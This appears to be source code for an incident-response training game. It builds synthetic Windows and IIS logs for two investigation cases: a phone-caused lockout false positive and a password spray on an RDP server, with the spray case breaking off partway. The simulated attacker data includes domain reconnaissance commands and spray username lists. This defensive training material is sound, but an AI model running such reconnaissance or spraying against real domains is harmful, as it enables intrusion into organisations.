/* ir-cases.js: the five investigation-room cases.
   Each case is data plus a build script: the events of the incident (tagged with the clue they
   prove), the ordinary activity around them, findings questions, response actions with a grade,
   what the attacker does if something is left open, and the debrief.
   Addresses are from the documentation ranges (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24). */
(function (G) {
'use strict';
const IR = G.IR;
if (!IR || !IR.Run) return;
const lc = s => String(s == null ? '' : s).toLowerCase();
const pad = n => String(n).padStart(2, '0');
const hm = d => pad(d.getHours()) + ':' + pad(d.getMinutes());
const dm = d => pad(d.getDate()) + '/' + pad(d.getMonth() + 1);
const AZ = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789';
const rid = (r, n) => Array.from({ length: n }, () => AZ[r.int(0, AZ.length - 1)]).join('');
/* base64 of UTF-16LE, as powershell -EncodedCommand expects */
const B64 = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';
function enc16(s) { const b = []; for (const ch of s) { const c = ch.charCodeAt(0); b.push(c & 255, c >> 8); } let o = ''; for (let i = 0; i < b.length; i += 3) { const n = (b[i] << 16) | ((b[i + 1] || 0) << 8) | (b[i + 2] || 0); o += B64[n >> 18 & 63] + B64[n >> 12 & 63] + (i + 1 < b.length ? B64[n >> 6 & 63] : '=') + (i + 2 < b.length ? B64[n & 63] : '='); } return o; }
const U = (run, sam) => run.w.user(sam);
const off = (run, sam) => { const u = U(run, sam); return !u || !u.enabled; };
const inGroup = (run, sam, g) => { const gg = run.w.group(g); return !!gg && gg.members.some(m => lc(m) === lc(sam)); };
const PWD = sam => `Set-ADAccountPassword -Identity ${sam} -Reset -NewPassword (Read-Host -AsSecureString 'New password')`;

/* common event shapes */
const NET_NTLM = (user, ws, ip) => ({ SubjectUserSid: 'S-1-0-0', SubjectUserName: '-', SubjectDomainName: '-', SubjectLogonId: '0x0', TargetUserName: user, LogonType: '3', LogonProcessName: 'NtLmSsp ', AuthenticationPackageName: 'NTLM', WorkstationName: ws, IpAddress: ip, LmPackageName: 'NTLM V2', KeyLength: '128' });
const NET_KRB = (user, ip, domain) => Object.assign({ SubjectUserSid: 'S-1-0-0', SubjectUserName: '-', SubjectDomainName: '-', SubjectLogonId: '0x0', TargetUserName: user, LogonType: '3', LogonProcessName: 'Kerberos', AuthenticationPackageName: 'Kerberos', WorkstationName: '-', IpAddress: ip }, domain ? { TargetDomainName: domain } : {});
const RDP = (host, user, ws, ip) => ({ SubjectUserSid: 'S-1-5-18', SubjectUserName: host + '$', SubjectLogonId: '0x3e7', TargetUserName: user, LogonType: '10', LogonProcessName: 'User32 ', AuthenticationPackageName: 'Negotiate', WorkstationName: ws, ProcessName: 'C:\\Windows\\System32\\svchost.exe', IpAddress: ip });
const PROC = (user, exe, cmd, parent, extra) => Object.assign({ SubjectUserName: user, NewProcessName: exe, CommandLine: cmd, ParentProcessName: parent }, extra || {});
const SB = (text, r) => ({ MessageNumber: '1', MessageTotal: '1', ScriptBlockText: text, ScriptBlockId: IR.guid(r).slice(1, -1), Path: '' });
const DA_PRIVS = 'SeSecurityPrivilege SeBackupPrivilege SeRestorePrivilege SeTakeOwnershipPrivilege SeDebugPrivilege SeSystemEnvironmentPrivilege SeLoadDriverPrivilege SeImpersonatePrivilege SeDelegateSessionUserImpersonatePrivilege SeEnableDelegationPrivilege';

/* ======================================================================== 1. the morning lockout */
const lockout = {
  id: 'lockout', n: 1, title: 'הנעילה של הבוקר', level: 1, levelLabel: 'מתחילים', minutes: 15, tutorial: true, freeHints: true,
  sub: 'עובדת ננעלת שוב ושוב. מתקפה, או משהו אחר?',
  alertAt: [8, 10], par: 18,
  vars(r) {
    return { phoneIp: '198.51.100.' + r.int(11, 60), phoneIpY: '198.51.100.' + r.int(61, 99), dev: 'Appl' + rid(r, 12), ua: 'Apple-iPhone15C2/2104.112' };
  },
  brief: v => ({
    from: 'אלי כץ · Helpdesk', channel: 'Teams, 08:09',
    text: [`רבקה שטרן ממשאבי אנוש ננעלה כבר שלוש פעמים הבוקר. שחררתי אותה פעמיים, ותוך כמה דקות היא שוב נעולה.`, `היא בטוחה שמישהו מנסה לפרוץ לה. אולי זה באמת מתקפה? תוכל לבדוק לפני שאני משחרר שוב?`],
    alert: { rule: 'Account lockout · 3 times in one hour', severity: 'בינונית', host: 'DC01', time: '08:10', details: [['חשבון', 'rivka.stern'], ['נעילות', `3 (מאז ${v.T.lock1})`], ['מצב', 'נעול כרגע']] },
  }),
  env: v => [['מדיניות נעילה', '5 ניסיונות שגויים בתוך 15 דקות. שחרור ידני בלבד (Helpdesk)'], ['שרתים שמעבירים יומנים ל-SOC01', 'DC01, DC02, FS01, MBX2, MBX3, RDS01'], ['קבצים שנאספו', 'יומני IIS של MBX2 ב-C:\\IR\\MBX2']],
  build(w, v) {
    const r = w.r; v.T = {};
    w.env.policy = { threshold: 5, duration: 0, window: 15 };
    w.noise(-2, w.t(9, 40));
    const rivka = w.user('rivka.stern');
    /* yesterday: her phone syncs fine all day, then she changes her password on her PC */
    const pw = w.t(17, 5, 12, -1); v.T.pw = hm(pw); v.T.pwDay = dm(pw);
    w.emit(4723, 'DC01', pw, { SubjectUserName: 'rivka.stern', TargetUserName: 'rivka.stern', PrivilegeList: '-' }, 'pwchange');
    rivka.pwdLastSet = pw;
    const easQ = cmd => `Cmd=${cmd}&User=rivka.stern&DeviceId=${v.dev}&DeviceType=iPhone`;
    let lastOk = null;
    for (let m = 8 * 60 + 5; m < 16 * 60 + 55; m += r.int(20, 45)) { lastOk = w.t(Math.floor(m / 60), m % 60, r.int(0, 59), -1); w.iis('MBX2', lastOk, { 'cs-method': 'POST', 'cs-uri-stem': '/Microsoft-Server-ActiveSync/default.eas', 'cs-uri-query': easQ(r.pick(['Ping', 'Sync', 'Ping', 'FolderSync'])), 'cs-username': 'CORP\\rivka.stern', 'c-ip': v.phoneIpY, 'cs(User-Agent)': v.ua, 'sc-status': '200', 'time-taken': String(r.int(300, 480000)) }); }
    v.T.lastOk = hm(lastOk);
    /* this morning: the phone keeps sending the old password */
    const fail = (t, locked) => {
      w.iis('MBX2', t, { 'cs-method': 'POST', 'cs-uri-stem': '/Microsoft-Server-ActiveSync/default.eas', 'cs-uri-query': easQ(r.pick(['Ping', 'Sync', 'FolderSync'])), 'c-ip': v.phoneIp, 'cs(User-Agent)': v.ua, 'sc-status': '401', 'sc-substatus': '1', 'sc-win32-status': locked ? '1909' : '1326', 'time-taken': String(r.int(8, 40)) }, 'device');
      w.emit(4625, 'MBX2', t, { SubjectUserSid: 'S-1-5-18', SubjectUserName: 'MBX2$', SubjectLogonId: '0x3e7', TargetUserName: 'rivka.stern', Status: locked ? '0xc0000234' : '0xc000006d', FailureReason: locked ? '%%2307' : '%%2313', SubStatus: locked ? '0x0' : '0xc000006a', LogonType: '8', LogonProcessName: 'Advapi  ', AuthenticationPackageName: 'Negotiate', WorkstationName: 'MBX2', ProcessName: 'C:\\Windows\\System32\\inetsrv\\w3wp.exe', ProcessId: '0x1c4c', IpAddress: v.phoneIp }, 'failures');
      if (!locked) w.emit(4771, 'DC01', w.at(t, 0, 1), { TargetUserName: 'rivka.stern', TargetSid: rivka.sid, Status: '0x18', IpAddress: '192.168.10.31' }, 'failures');
    };
    const burst = (h, m) => { let t = w.t(h, m, r.int(0, 20)), last = t; for (let i = 0; i < 5; i++) { fail(t, false); last = t; t = w.at(t, 0, r.int(25, 50)); } return w.at(last, 0, 1); };
    const lock = (t, n) => { w.emit(4740, 'DC01', t, { SubjectUserSid: 'S-1-5-18', SubjectUserName: 'DC01$', SubjectLogonId: '0x3e7', TargetUserName: 'rivka.stern', TargetDomainName: 'MBX2' }, 'lockouts'); v.T['lock' + n] = hm(t); };
    const lockedTries = (from, to) => { for (let t = w.at(from, r.int(2, 4)); t < to; t = w.at(t, r.int(3, 6), r.int(0, 50))) fail(t, true); };
    const unlock = (h, m) => { const t = w.t(h, m, r.int(0, 59)); w.emit(4767, 'DC01', t, { SubjectUserName: 'eli.katz', TargetUserName: 'rivka.stern' }); return t; };
    let t1 = burst(7, 19); lock(t1, 1);
    const u1 = unlock(7, 49); lockedTries(t1, u1); v.T.unlock1 = hm(u1);
    /* at her desk at 07:46 she cannot sign in */
    w.emit(4625, 'WS-HR-01', w.t(7, 46, 12), { SubjectUserSid: 'S-1-5-18', SubjectUserName: 'WS-HR-01$', SubjectLogonId: '0x3e7', TargetUserName: 'rivka.stern', Status: '0xc0000234', FailureReason: '%%2307', SubStatus: '0x0', LogonType: '2', LogonProcessName: 'User32 ', AuthenticationPackageName: 'Negotiate', WorkstationName: 'WS-HR-01', ProcessName: 'C:\\Windows\\System32\\svchost.exe', IpAddress: '127.0.0.1', IpPort: '0' });
    let t2 = burst(7, 51); lock(t2, 2);
    const u2 = unlock(8, 0); lockedTries(t2, u2); v.T.unlock2 = hm(u2);
    let t3 = burst(8, 2); lock(t3, 3);
    lockedTries(t3, w.t(8, 12));
    rivka.locked = true; rivka.badPwdCount = 5; rivka.lastLogon = w.t(7, 48, 3, -1);
    /* everyone else's mail: Outlook, phones, OWA and Exchange's own health probes */
    const users = IR.STAFF.filter(s => s[0] !== 'rivka.stern');
    for (const day of [-1, 0]) {
      const end = day === 0 ? w.t(9, 40) : w.t(23, 59, 0, -1);
      for (let m = 0; m < 24 * 60; m += 15) { const t = w.t(Math.floor(m / 60), m % 60, r.int(0, 59), day); if (t > end) break; w.iis('MBX2', t, { 'cs-uri-stem': '/owa/healthcheck.htm', 'c-ip': '127.0.0.1', 'cs(User-Agent)': 'AMProbe/Local/ClientAccess', 'time-taken': String(r.int(2, 9)) }); }
      for (const [sam, , ip] of users) {
        const start = r.int(7 * 60 + 30, 9 * 60 + 20);
        for (let k = 0; k < r.int(2, 5); k++) { const m = start + k * r.int(40, 120); const t = w.t(Math.floor(m / 60), m % 60, r.int(0, 59), day); if (t > end) break; w.iis('MBX2', t, { 'cs-method': 'POST', 'cs-uri-stem': '/mapi/emsmdb/', 'cs-uri-query': 'MailboxId=' + IR.guid(r).slice(1, 9) + '@corp.local', 'cs-username': 'CORP\\' + sam, 'c-ip': ip, 'cs(User-Agent)': 'Microsoft+Office/16.0+(Windows+NT+10.0;+Microsoft+Outlook+16.0.17928;+Pro)', 'time-taken': String(r.int(20, 900)) }); }
        if (r.chance(0.45)) { const m = r.int(6 * 60 + 30, 21 * 60); const t = w.t(Math.floor(m / 60), m % 60, r.int(0, 59), day); if (t <= end) w.iis('MBX2', t, { 'cs-method': 'POST', 'cs-uri-stem': '/Microsoft-Server-ActiveSync/default.eas', 'cs-uri-query': `Cmd=Sync&User=${sam}&DeviceId=${r.pick(['Appl', 'Andr'])}${rid(r, 12)}&DeviceType=${r.pick(['iPhone', 'Android'])}`, 'cs-username': 'CORP\\' + sam, 'c-ip': '198.51.100.' + r.int(100, 200), 'cs(User-Agent)': r.pick(['Outlook-iOS/2.0', 'Outlook-Android/2.0', 'Apple-iPhone14C3/2104.112']), 'time-taken': String(r.int(100, 2000)) }); }
      }
    }
    w.iisFile('MBX2', true);
  },
  clues: [
    { key: 'lockouts', lane: 'symptom', title: 'שלוש נעילות, מקור אחד', mitre: null,
      text: v => `rivka.stern ננעלה ב-${v.T.lock1}, ${v.T.lock2} ו-${v.T.lock3} (אירוע 4740 ב-DC01). בכל הפעמים Caller Computer Name הוא MBX2, שרת ה-Exchange, ולא התחנה שלה.`,
      hint1: 'בכל נעילה בקר התחום רושם 4740. השדה Caller Computer Name אומר מאיזה מחשב הגיעו הניסיונות השגויים.',
      hint2: "Get-WinEvent -FilterHashtable @{LogName='ForwardedEvents'; Id=4740} | Format-List TimeCreated, Message" },
    { key: 'failures', lane: 'source', title: 'כשלונות דרך IIS', mitre: null,
      text: v => `ב-MBX2 יש 4625 עבור rivka.stern מסוג 8 (NetworkCleartext) דרך w3wp.exe: אימות Basic של IIS, כלומר ActiveSync או OWA, מהכתובת ${v.phoneIp}.`,
      hint1: 'MBX2 מעביר את היומן שלו. חפשו שם 4625 (כניסה שנכשלה) ושימו לב לסוג הכניסה, לתהליך ולכתובת.',
      hint2: "Get-WinEvent -FilterHashtable @{LogName='ForwardedEvents'; Id=4625; Data='rivka.stern'} -MaxEvents 20 | Format-Table TimeCreated, MachineName, @{n='Type';e={$_.Properties[10].Value}}, @{n='Process';e={$_.Properties[18].Value}}, @{n='IP';e={$_.Properties[19].Value}} -AutoSize" },
    { key: 'device', lane: 'source', title: 'המכשיר', mitre: null,
      text: v => `ביומן ה-IIS של MBX2: בקשות ActiveSync עם User=rivka.stern ו-DeviceType=iPhone (DeviceId ${v.dev}) נדחות ב-401. זה הטלפון שלה. אותו DeviceId סנכרן בהצלחה (200) אתמול עד ${v.T.lastOk}, מכתובת סלולר אחרת.`,
      hint1: 'יומני IIS של MBX2 נאספו ל-C:\\IR\\MBX2. כל בקשת ActiveSync כוללת את שם המשתמש ואת סוג המכשיר. שימו לב: יומני IIS נכתבים בשעון UTC.',
      hint2: "Select-String -Path C:\\IR\\MBX2\\*.log -Pattern 'rivka' | Select-Object -Last 15" },
    { key: 'pwchange', lane: 'cause', title: 'החלפת סיסמה', mitre: null, ad: { sam: 'rivka.stern', props: ['PasswordLastSet'] },
      text: v => `רבקה החליפה סיסמה ב-${v.T.pwDay} ב-${v.T.pw} (4723, וגם PasswordLastSet ב-AD). מאז הטלפון שולח את הסיסמה הישנה.`,
      hint1: 'מתי הסיסמה של רבקה הוחלפה לאחרונה? זה מופיע גם ב-AD וגם ביומן של DC01 (אירוע 4723).',
      hint2: 'Get-ADUser rivka.stern -Properties PasswordLastSet, LockedOut, BadLogonCount' },
    { key: 'policy', lane: 'cause', title: 'מדיניות הנעילה', mitre: null, obj: /ADDefaultDomainPasswordPolicy$/,
      text: () => 'מדיניות הדומיין: 5 ניסיונות שגויים בתוך 15 דקות נועלים את החשבון, והשחרור ידני. טלפון שמנסה כל חצי דקה נועל אותה תוך שתי דקות מכל שחרור.',
      hint1: 'כמה ניסיונות שגויים נועלים חשבון, ולכמה זמן? זו מדיניות הסיסמאות של הדומיין.',
      hint2: 'Get-ADDefaultDomainPasswordPolicy' },
  ],
  findings: v => [
    { id: 'cause', q: 'מה גורם לנעילות?', opts: ['מתקפת ניחוש סיסמאות מבחוץ', 'הטלפון של רבקה מנסה להתחבר לדואר עם הסיסמה הישנה', 'התחנה של רבקה נגועה', 'תקלה בשרת Exchange'], ans: 1, explain: 'אותו DeviceId של iPhone סנכרן בהצלחה עד אתמול, והתחיל להיכשל אחרי החלפת הסיסמה. כל הכשלונות מגיעים מ-ActiveSync.' },
    { id: 'src', q: 'לפי 4740, מאיזה מחשב הגיעו הניסיונות השגויים?', opts: ['WS-HR-01 (התחנה שלה)', 'DC01', 'MBX2 (Exchange)', 'SOC01'], ans: 2, explain: 'Caller Computer Name באירוע 4740 הוא MBX2. בקר התחום רואה את השרת שביקש את האימות, לא את הטלפון שמאחוריו.' },
    { id: 'ip', q: `הכתובת ${v.phoneIp} היא...`, opts: ['כתובת של תוקף בחו״ל', 'הכתובת הציבורית של הטלפון ברשת הסלולרית', 'שרת ה-VPN של החברה', 'ה-Load Balancer של Exchange'], ans: 1, explain: 'כתובת חיצונית לא אומרת תוקף. User-Agent של iPhone, DeviceId קבוע ו-User=rivka.stern מראים שזה המכשיר שלה. כתובות סלולר מתחלפות, ה-DeviceId לא.' },
    { id: 'sec', q: 'האם זה אירוע אבטחה?', opts: ['כן, החשבון נפרץ', 'לא. זו התראת שווא (False Positive) שנובעת מתצורה בצד המשתמשת', 'כן, צריך לדווח להנהלה', 'אי אפשר לדעת'], ans: 1, explain: 'אין ניסיון מסיסמאות שונות, אין שמות משתמש אחרים ואין הצלחה. רק מכשיר אחד עם סיסמה ישנה.' },
    { id: 'prevent', q: 'מה ימנע את זה בפעם הבאה?', opts: ['לבטל את מדיניות הנעילה', 'להעביר את ActiveSync לאימות מודרני (OAuth), ולהזכיר לעובדים לעדכן סיסמה בכל המכשירים', 'להעלות את הסף ל-50 ניסיונות', 'לחסום טלפונים מהדואר'], ans: 1, explain: 'עם OAuth הטלפון מבקש מהמשתמש להתחבר מחדש במקום לשלוח שוב ושוב סיסמה שגויה. ביטול הנעילה פותח פתח לניחוש סיסמאות.' },
  ],
  actions: (v, run) => [
    { id: 'unlock', group: 'ps', label: 'שחרור הנעילה של rivka.stern', cmd: 'Unlock-ADAccount -Identity rivka.stern', check: run => { const u = U(run, 'rivka.stern'); return !!u && !u.locked; }, grade: 'required', why: 'רבקה צריכה לעבוד. אבל שחרור לבד לא מספיק: בלי לטפל בטלפון היא תינעל שוב.' },
    { id: 'phone', group: 'comm', label: 'לבקש מרבקה לעדכן את הסיסמה בטלפון (הגדרות > Mail > החשבון)', grade: 'required', cost: 3, apply: run => { run.flags.phoneFixed = true; }, reply: 'רבקה: "לא ידעתי שהטלפון שומר את הסיסמה! עדכנתי, והמייל עובד."', why: 'זה מטפל בגורם עצמו.' },
    { id: 'ticket', group: 'comm', label: 'לתעד בכרטיס: התראת שווא, הסיבה והפתרון', grade: 'good', cost: 1, why: 'תיעוד חוסך חקירה חוזרת בפעם הבאה שזה יקרה, לה או לעובד אחר.' },
    { id: 'modern', group: 'comm', label: 'להמליץ על מעבר ל-Modern Authentication ב-ActiveSync', grade: 'good', cost: 1, why: 'זה מונע את סוג התקלה הזה מהשורש.' },
    { id: 'reset', group: 'ps', label: 'איפוס הסיסמה של rivka.stern', cmd: PWD('rivka.stern'), check: run => run.pwdResets('rivka.stern') > 0, grade: 'harmful', why: 'איפוס לא פותר: הטלפון ימשיך לשלוח סיסמה שגויה, ועכשיו גם רבקה צריכה סיסמה חדשה.' },
    { id: 'disable', group: 'ps', label: 'השבתת החשבון rivka.stern', cmd: 'Disable-ADAccount -Identity rivka.stern', check: run => off(run, 'rivka.stern'), grade: 'harmful', why: 'השבתה של עובדת בגלל טלפון עם סיסמה ישנה עוצרת את העבודה שלה ולא פותרת כלום.' },
    { id: 'blockip', group: 'net', label: `חסימת ${v.phoneIp} ב-Firewall`, grade: 'harmful', cost: 2, why: 'זו הכתובת של הטלפון שלה ברשת סלולרית, שגם לקוחות אחרים של אותה חברה משתפים. החסימה לא פותרת ולא מגינה.' },
    { id: 'isolate', group: 'edr', label: 'בידוד WS-HR-01 (התחנה של רבקה)', grade: 'harmful', cost: 2, why: 'אין שום עדות לבעיה בתחנה. הבידוד רק משבית את העבודה שלה.' },
    { id: 'wipe', group: 'edr', label: 'מחיקה מרחוק (Remote Wipe) של הטלפון דרך Exchange', grade: 'harmful', cost: 2, why: 'Remote Wipe מוחק את כל המכשיר, כולל תמונות ותוכן פרטי. זה צעד לטלפון שאבד או נגנב, לא לסיסמה ישנה.' },
  ],
  after(run) {
    if (run.flags.phoneFixed) return [];
    const u = U(run, 'rivka.stern'), v = run.v, evs = [];
    for (let i = 0; i < 5; i++) evs.push(run.ev(4625, 'MBX2', 4 + i * 0.6, { SubjectUserSid: 'S-1-5-18', SubjectUserName: 'MBX2$', SubjectLogonId: '0x3e7', TargetUserName: 'rivka.stern', Status: '0xc000006d', FailureReason: '%%2313', SubStatus: '0xc000006a', LogonType: '8', LogonProcessName: 'Advapi  ', AuthenticationPackageName: 'Negotiate', WorkstationName: 'MBX2', ProcessName: 'C:\\Windows\\System32\\inetsrv\\w3wp.exe', ProcessId: '0x1c4c', IpAddress: v.phoneIp }, 'failures'));
    evs.push(run.ev(4740, 'DC01', 7, { SubjectUserSid: 'S-1-5-18', SubjectUserName: 'DC01$', SubjectLogonId: '0x3e7', TargetUserName: 'rivka.stern', TargetDomainName: 'MBX2' }, 'lockouts'));
    return [{ key: 'relock', title: 'רבקה שוב נעולה', text: 'עשרים דקות אחר כך רבקה מתקשרת שוב: "אני שוב נעולה!" הטלפון עדיין שולח את הסיסמה הישנה, ו-MBX2 נעל אותה פעם רביעית.', events: evs, apply: () => { if (u) { u.locked = true; u.badPwdCount = 5; } } }];
  },
  debrief: v => ({
    verdict: 'התראת שווא: הטלפון של העובדת, לא תוקף.',
    story: [[`אתמול ${v.T.lastOk}`, 'ה-iPhone שלה מסנכרן דואר בהצלחה, בפעם האחרונה עם הסיסמה הקודמת.'], [`אתמול ${v.T.pw}`, 'רבקה החליפה סיסמה במחשב שלה (4723).'], [v.T.lock1, 'הבוקר הטלפון שלח את הסיסמה הישנה 5 פעמים דרך ActiveSync, ו-MBX2 נעל אותה (4740).'], [`${v.T.unlock1}, ${v.T.unlock2}`, 'אלי שחרר את הנעילה, והטלפון נעל אותה שוב תוך דקות.'], ['08:10', 'החקירה הגיעה אליכם.']],
    lessons: ['ב-4740 השדה Caller Computer Name אומר מאיזה מחשב הגיעו הניסיונות. אם זה שרת Exchange, חפשו מכשיר נייד.', 'סוג כניסה 8 (NetworkCleartext) עם w3wp.exe הוא אימות Basic דרך IIS: ActiveSync, OWA או EWS.', 'כתובת חיצונית היא לא הוכחה לתוקף. בדקו קודם אם זה המשתמש עצמו, ברשת סלולרית.', 'שחרור נעילה בלי לטפל בגורם רק מחכה לנעילה הבאה.', 'גם התראת שווא היא תוצאה: מתעדים, מסבירים לעובדת וממליצים איך למנוע.'],
    mitre: [],
  }),
};

/* ======================================================================== 2. password spray */
const SPRAY_REAL = ['yossi.cohen', 'noa.mizrahi', 'maya.bar', 'rivka.stern', 'eli.katz', 'dana.levi', 'shimi', 'avi.friedman', 'dan.peretz', 'gili.shani', 'omer.tal', 'lior.ben', 'shira.aviv', 'tom.gold', 'tal.vardi', 'michal.sasson', 'erez.golan', 'hila.peled', 'yael.harari', 'oren.shalev', 'roni.kaplan', 'adi.levin', 'itai.bendavid', 'Administrator', 'svc-backup'];
const SPRAY_FAKE = ['admin', 'test', 'scanner', 'backup', 'sqladmin', 'user1', 'office', 'reception', 'support', 'finance', 'moshe.levi', 'david.cohen', 'john.smith', 'sarah.levi', 'avi.cohen'];
const spray = {
  id: 'spray', n: 2, title: 'סיסמת החורף', level: 2, levelLabel: 'בינוני', minutes: 25,
  sub: 'עשרות כשלונות בשרת ה-RDP לפני הזריחה, ואז הצלחה אחת.',
  alertAt: [6, 10], par: 25,
  vars(r) {
    return { atkIp: '203.0.113.' + r.int(60, 99), atkIp2: '203.0.113.' + r.int(120, 160), atkHost: 'DESKTOP-' + rid(r, 7), vendorIp: '198.51.100.' + r.int(30, 49), names: r.shuffle(SPRAY_REAL.concat(SPRAY_FAKE)) };
  },
  brief: v => ({
    from: 'SIEM', channel: 'התראה אוטומטית, 06:10',
    text: ['הכלל "ריבוי כשלונות ואחריהם הצלחה" הופעל על שרת ה-Remote Desktop.', 'אף אחד עוד לא הגיע למשרד. מה קרה פה בחצי השעה האחרונה, ומה צריך לעשות עכשיו?'],
    alert: { rule: 'Multiple failed logons followed by success', severity: 'גבוהה', host: 'RDS01', time: '06:10', details: [['כשלונות', `${v.failN} ב-16 דקות`], ['הצלחות', '1 לפחות'], ['מקור', 'לא מזוהה בהתראה']] },
  }),
  env: v => [['RDS01', 'שרת Remote Desktop פנימי (192.168.10.40)'], ['מדיניות נעילה', '5 ניסיונות שגויים בתוך 15 דקות'], ['שרתים שמעבירים יומנים ל-SOC01', 'DC01, DC02, FS01, MBX2, MBX3, RDS01'], ['קבצים שנאספו', 'ייצוא כללי ה-NAT מחומת האש: C:\\IR\\FW']],
  build(w, v) {
    const r = w.r; v.T = {};
    w.env.policy = { threshold: 5, duration: 15, window: 15 };
    w.noise(-2, w.t(8, 0));
    const avi = w.user('avi.friedman'); avi.pwdNeverExpires = true;
    w.addUser({ sam: 'vendor.ext', display: 'Integrat Support', ou: 'OU=Service Accounts,DC=corp,DC=local', description: 'Integrat Ltd - ERP support (temporary, ticket 4471)', department: 'Vendors', created: w.t(10, 0, 0, -150), pwdLastSet: w.t(9, 0, 0, -40), lastLogon: w.t(5, 31, 0), memberOf: ['Remote Desktop Users'] });
    /* the vendor's nightly maintenance: every morning around 05:30, from the vendor's office */
    for (const day of [-2, -1, 0]) {
      const t = w.t(5, r.int(26, 33), r.int(0, 59), day);
      w.emit(4624, 'RDS01', t, RDP('RDS01', 'vendor.ext', 'INTEGRAT-LT14', v.vendorIp), 'exposure');
      w.emit(4634, 'RDS01', w.at(t, r.int(25, 40)), { TargetUserName: 'vendor.ext', LogonType: '10' });
      if (day === 0) v.T.vendor = hm(t);
    }
    /* the spray: two rounds, every name twice at most, so nobody is locked out */
    const round = (h, m, success) => {
      let t = w.t(h, m, r.int(0, 30));
      for (const name of v.names) {
        const exists = !!w.user(name);
        if (success && name === 'avi.friedman') {
          w.emit(4776, 'DC01', t, { TargetUserName: name, Workstation: v.atkHost, Status: '0x0' }, 'success');
          const lid = IR.hex(r, 7);
          w.emit(4624, 'RDS01', w.at(t, 0, 1), Object.assign(NET_NTLM(name, v.atkHost, v.atkIp), { TargetLogonId: lid }), 'success');
          const t10 = w.at(t, 0, 19); v.T.success = hm(t10);
          w.emit(4624, 'RDS01', t10, RDP('RDS01', name, v.atkHost, v.atkIp), 'success');
          avi.lastLogon = t10;
        } else {
          w.emit(4625, 'RDS01', t, { SubjectUserSid: 'S-1-0-0', SubjectUserName: '-', SubjectDomainName: '-', SubjectLogonId: '0x0', TargetUserName: name, TargetDomainName: '', Status: '0xc000006d', FailureReason: '%%2313', SubStatus: exists ? '0xc000006a' : '0xc0000064', LogonType: '3', LogonProcessName: 'NtLmSsp ', AuthenticationPackageName: 'NTLM', WorkstationName: v.atkHost, ProcessName: '-', IpAddress: v.atkIp }, 'spray');
          w.emit(4776, 'DC01', w.at(t, 0, 1), { TargetUserName: name, Workstation: v.atkHost, Status: exists ? '0xc000006a' : '0xc0000064' }, 'spray');
        }
        t = w.at(t, 0, r.int(4, 11));
      }
      return t;
    };
    v.T.start = '05:41';
    round(5, 41, true); const last = round(5, 50, false); v.T.end = hm(last);
    v.failN = w.events.filter(e => e.id === 4625 && e.tag === 'spray').length;
    /* the attacker, as avi.friedman on RDS01, looks around */
    let t = w.t(5, 46, 5);
    const cmds = [['C:\\Windows\\System32\\cmd.exe', 'cmd.exe', 'C:\\Windows\\explorer.exe'], ['C:\\Windows\\System32\\whoami.exe', 'whoami /all', 'C:\\Windows\\System32\\cmd.exe'], ['C:\\Windows\\System32\\net.exe', 'net group "Domain Admins" /domain', 'C:\\Windows\\System32\\cmd.exe'], ['C:\\Windows\\System32\\nltest.exe', 'nltest /dclist:corp.local', 'C:\\Windows\\System32\\cmd.exe'], ['C:\\Windows\\System32\\net.exe', 'net view \\\\FS01', 'C:\\Windows\\System32\\cmd.exe']];
    for (const [exe, cmd, parent] of cmds) { w.emit(4688, 'RDS01', t, PROC('avi.friedman', exe, cmd, parent), exe.endsWith('cmd.exe') ? null : 'discovery'); t = w.at(t, 0, r.int(20, 70)); }
    v.T.recon = '05:46';
    /* 06:02: from RDS01 to the file server, into the Finance share */
    const t2 = w.t(6, 2, 14), lid = IR.hex(r, 7); v.T.fs = hm(t2);
    w.emit(4624, 'FS01', t2, Object.assign(NET_KRB('avi.friedman', '192.168.10.40'), { TargetLogonId: lid }), 'lateral');
    w.emit(5140, 'FS01', w.at(t2, 0, 1), { SubjectUserName: 'avi.friedman', SubjectLogonId: lid, ObjectType: 'File', IpAddress: '192.168.10.40', ShareName: '\\\\*\\Finance', ShareLocalPath: '\\??\\E:\\Shares\\Finance', AccessMask: '0x1', AccessList: '%%4416' }, 'lateral');
    const files = ['Salaries\\Salaries-2026-Q3.xlsx', 'Budget\\Budget-2027-draft.xlsx', 'Salaries\\Bonuses-2026.xlsx'];
    files.forEach((f, i) => w.emit(5145, 'FS01', w.at(t2, 1 + i, r.int(0, 40)), { SubjectUserName: 'avi.friedman', SubjectLogonId: lid, ObjectType: 'File', IpAddress: '192.168.10.40', ShareName: '\\\\*\\Finance', ShareLocalPath: '\\??\\E:\\Shares\\Finance', RelativeTargetName: f, AccessMask: '0x120089', AccessList: '%%1538 %%1541 %%4416 %%4419 %%4423', AccessReason: '%%1538: %%1801 D:(A;OICI;0x1200a9;;;DU)\n\t\t\t\t%%4416: %%1801 D:(A;OICI;0x1200a9;;;DU)' }, 'lateral'));
    /* staff who start early use RDS01 from inside */
    for (const [sam, ws, ip] of IR.STAFF.slice(9, 13)) for (const day of [-2, -1]) { const tt = w.t(9, r.int(0, 59), r.int(0, 59), day); w.emit(4624, 'RDS01', tt, RDP('RDS01', sam, ws, ip)); w.emit(4634, 'RDS01', w.at(tt, r.int(60, 200)), { TargetUserName: sam, LogonType: '10' }); }
    /* the firewall's NAT rules, exported by the network team at 06:20 */
    w.doc('C:\\IR\\FW\\nat-rules.txt', [
      `# FW-EDGE01 - NAT / virtual IP rules - exported ${dm(w.t(6, 20))} 06:20 by netops`,
      '# id  name                    ext-port  forward-to            status   created     comment',
      '  12  OWA-HTTPS               443       192.168.10.31:443     enable   2023-03-02  Exchange OWA/ActiveSync',
      '  17  SSL-VPN                 10443     (local)               enable   2022-11-15  remote access, MFA required',
      ['  23  RDS-Vendor-Integrat     3389      192.168.10.40:3389    enable   2025-06-11  "temporary - Integrat ERP support, remove after go-live"', 'exposure'],
      '  31  WEB-Vendors-Portal      443       192.168.10.30:443     enable   2024-09-01  vendor portal (WEB01)',
      '  40  SMTP-in                 25        192.168.10.31:25      enable   2023-03-02  mail',
    ]);
  },
  clues: [
    { key: 'spray', lane: 'initial-access', title: 'ריסוס סיסמאות', mitre: ['T1110.003', 'Password Spraying'], agg: true, need: 10,
      text: v => `בין ${v.T.start} ל-${v.T.end} הגיעו מ-${v.atkIp} ניסיונות כניסה ל-${v.names.length} שמות משתמש שונים, כל שם פעמיים לכל היותר. מעט ניסיונות להרבה חשבונות: ריסוס סיסמאות, שנשאר מתחת לסף הנעילה. חלק מהשמות לא קיימים (0xC0000064).`,
